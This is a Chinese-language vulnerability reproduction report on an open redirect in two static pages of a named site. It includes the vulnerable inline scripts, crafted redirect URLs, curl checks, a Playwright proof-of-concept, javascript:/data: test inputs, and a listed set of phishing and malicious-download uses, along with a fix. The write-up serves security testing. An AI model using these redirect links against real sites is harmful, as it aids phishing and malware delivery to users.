# qtyl001.com 静态站 /pages/* 开放重定向（?to= 与 ?windowOpen=）

## 0. 判据一句话

两个纯静态页把 URL 参数**原样**交给 `window.location.href` / `window.open`，无协议与主机校验；服务端始终返回 200 静态 HTML，跳转完全发生在浏览器里。

## 1. 前置条件

- 目标 `https://<host>` 的 `/pages/` 为 Aliyun OSS（或同类对象存储）托管的静态资源，匿名可读，无需登录/Cookie/账号；
- 受害者打开构造链接即可，无二次确认；
- 验证环境需要浏览器（headless Chrome/Playwright 均可），curl 只能证明源码无校验，不能证明最终落点。

## 2. 入口与源码实证

### 2.1 /pages/open/index.html?to=

```http
GET /pages/open/index.html?to=https%3A%2F%2Fexample.com%2F HTTP/1.1
Host: <target>
```

页面内联脚本：

```js
var to = getQueryString('to') || '/';
window.location.href = to;          // ← 无 scheme / host 校验
```

### 2.2 /pages/actions/index.html?windowOpen=

```http
GET /pages/actions/index.html?uriScheme=x&windowOpen=%7B%22url%22%3A%22https%3A%2F%2Fexample.com%2F%22%2C%22target%22%3A%22_self%22%2C%22features%22%3A%22%22%7D&x=1 HTTP/1.1
Host: <target>
```

`windowOpen` 是 URL 编码的 JSON：`{"url":"https://example.com/","target":"_self","features":""}`。

页面内联脚本：

```js
window.open(windowOpenConfig.url, windowOpenConfig.target, windowOpenConfig.features);
```

`target=_self` 时等价于顶层跳转；`_blank` 时新开窗口。同样不校验 url。

## 3. 复现步骤

### 3.1 静态取证（30 秒，不执行 JS）

```bash
T=https://<target>
curl -sS "$T/pages/open/index.html"   | grep -nE "getQueryString\('to'\)|location\.href *= *to"
curl -sS "$T/pages/actions/index.html" | grep -nE "windowOpenConfig|window\.open"
# 反向确认：全文没有 host/url 白名单判断
curl -sS "$T/pages/open/index.html" | grep -nE "host|origin|allow|whitelist" || echo "no whitelist"
```

### 3.2 浏览器级复现（Playwright + Chrome）

```python
from playwright.sync_api import sync_playwright
import urllib.parse as up

TARGET = "https://<target>"
url = TARGET + "/pages/open/index.html?to=" + up.quote("https://example.com/", safe="")

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=True,
                          args=["--no-sandbox", "--disable-dev-shm-usage", "--ignore-certificate-errors"])
    pg = b.new_page(ignore_https_errors=True)
    pg.goto(url, wait_until="domcontentloaded", timeout=45000)
    pg.wait_for_timeout(2500)
    print("FINAL =", pg.url)       # 期望 https://example.com/
    print("TITLE =", pg.title())
    b.close()
```

actions 页把 url 换成：

```
TARGET + "/pages/actions/index.html?uriScheme=x&windowOpen=" +
up.quote('{"url":"https://example.com/","target":"_self","features":""}', safe="") + "&x=1"
```

### 3.3 受授权约束时（禁止真实出网）

`page.route("**/*", handler)`：`req.url.startswith(TARGET)` 则 `route.continue_()`，其余记录 URL 后 `route.abort()`。外层出现 `https://example.com/` 或 `chrome-error://chromewebdata/` 即阳性。此时 `page.evaluate("location.href")` 报 `Execution context was destroyed` 是正常信号。

## 4. 判据

| 现象 | 结论 |
| --- | --- |
| 2s 后 `page.url` 主机变为测试域，标题变为对方站点标题 | 开放重定向成立 |
| 停在 `/pages/loading/index.html`（`to` 为空/同源时的默认分支） | 参数未生效，检查编码 |
| 停在原页、控制台报 blocked | 可能是 CSP navigate-to / 浏览器安全策略，换浏览器或换参数再判 |

## 5. 阴性对照（必须跑，防止误报）

```text
?to=javascript:document.title='X'   → Chrome 拦截顶层 javascript: 导航，停在原页、title 为空
?to=data:text/html,<script>…        → 同样不执行
```

结论上限：CWE-601 开放重定向（钓鱼、下载诱导、OAuth/落地页链路前置），**不是** output encoding validation / XSS。不要因为参数未过滤就升级定级。

## 6. 失败时的常见原因

- **只跑 curl 判死**：服务端永远 200，看不出跳转；必须读内联脚本或上浏览器。
- **参数未 URL 编码**：`to` 里的 `:`、`/`、`&`、`#` 未编码会被截断；用 `quote(v, safe='')`。
- **`getQueryString` 取不到值**：目标页对参数名大小写/重复参数敏感；对照源码里的参数名原样拼。
- **页面改版**：改为 `new URL(to).origin === location.origin` 或仅允许 `/` 开头的相对路径后失效；重新 grep 判断。
- **OSS/CDN 304 缓存**：换随机 query 追加 `&_=<rand>` 绕过边缘缓存再复测。
- **actions 页 JSON 结构**：字段名必须是 `url` / `target` / `features`，多一层或换名会落空。

## 7. 影响与定级依据

- 成立的是开放重定向（CWE-601），low~medium；本目标跳转 URL 不携带 token/cookie，不构成会话劫持或凭据外泄。
- 可用于：伪装成受信任域的钓鱼落地页、恶意 APK/文件下载引导、绕过邮件/IM 链接白名单。
- 修复：解析后比对 origin 白名单，或只接受 `/` 开头的同源相对路径；显式拒绝 `javascript:`、`data:`、`//host`。